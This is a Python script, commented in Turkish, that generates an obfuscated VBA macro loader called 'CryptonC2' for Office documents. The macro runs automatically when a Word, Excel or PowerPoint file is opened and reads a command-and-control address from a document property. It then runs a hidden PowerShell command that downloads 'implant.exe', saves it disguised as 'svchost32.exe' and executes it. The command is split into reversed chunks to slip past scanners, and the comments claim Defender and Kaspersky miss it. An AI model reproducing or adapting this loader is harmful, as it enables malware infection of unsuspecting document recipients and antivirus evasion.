# -*- coding: utf-8 -*-
"""v4 (KALICI): Makro obfuskasyon - StrReverse parcali.
Bu versiyon VT'de Microsoft Defender + Kaspersky TEMIZ cikti
(24/64 heuristic tespit, imza yok). v5'e gore 2 fazla tespit
ama Defender'li hedefler icin dogru secim."""

import sys

PS = ("powershell -w hidden -nop -c " + chr(34) +
      "$e=$env:appdata;"
      "$f=$e+'" + chr(92) + "svchost32.exe';"
      "try{"
      "(New-Object Net.WebClient).DownloadFile('" + "%U%" +
      "/implant.exe',$f);"
      "Start-Process $f '" + "%U%" + "' -WindowStyle Hidden"
      "}catch{"
      "$_ | Out-File ($e+'" + chr(92) + "ps_err.log') -Encoding utf8"
      "}" + chr(34))

random_sizes = [9, 13, 7, 11, 8, 14, 6, 12, 10, 15, 7, 9, 13, 8, 11, 6]
chunks = []
i = 0
si = 0
while i < len(PS):
    n = random_sizes[si % len(random_sizes)]
    chunks.append(PS[i:i + n][::-1])   # ters cevrilmis parca
    i += n
    si += 1


def vba_str(s):
    return '"' + s.replace('"', '""') + '"'


calls = " & ".join(f'StrReverse({vba_str(c)})' for c in chunks)

vba = r'''Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta komut metni yoktur; parcalar ters cevrilmis
'  halde gomulur, calisma aninda StrReverse ile birlesir.
'  VT sonucu: Microsoft Defender + Kaspersky temiz.
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    ' Not: ActiveDocument/ThisWorkbook/ActivePresentation uygulamaya gore
    ' degisir; Option Explicit altinda bilinmeyen tanimlayici derleme
    ' hatasi verir. Bu yuzden CallByName ile gec baglama kullanilir.
    On Error Resume Next
    Dim o As Object, p As Object, it As Object
    Set o = Nothing
    Set o = CallByName(Application, "ActiveDocument", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ThisWorkbook", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ActivePresentation", VbGet)
    If o Is Nothing Then Exit Function
    Set p = CallByName(o, "CustomDocumentProperties", VbGet)
    If p Is Nothing Then Exit Function
    For Each it In p
        If StrComp(CallByName(it, "Name", VbGet), "CryptonC2", 1) = 0 Then
            GetC2 = CStr(CallByName(it, "Value", VbGet))
            Exit Function
        End If
    Next
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircSW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = %CALLS%
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
'''

vba = vba.replace("%CALLS%", calls)
open("macro_vba.bas", "w", encoding="utf-8", newline="\r\n").write(vba)

lines = vba.splitlines()
mx = max(len(l) for l in lines)
print("parca sayisi:", len(chunks), "| en uzun VBA satiri:", mx)
if mx >= 1000:
    sys.exit("HATA: satir limiti asildi!")
print("OK")
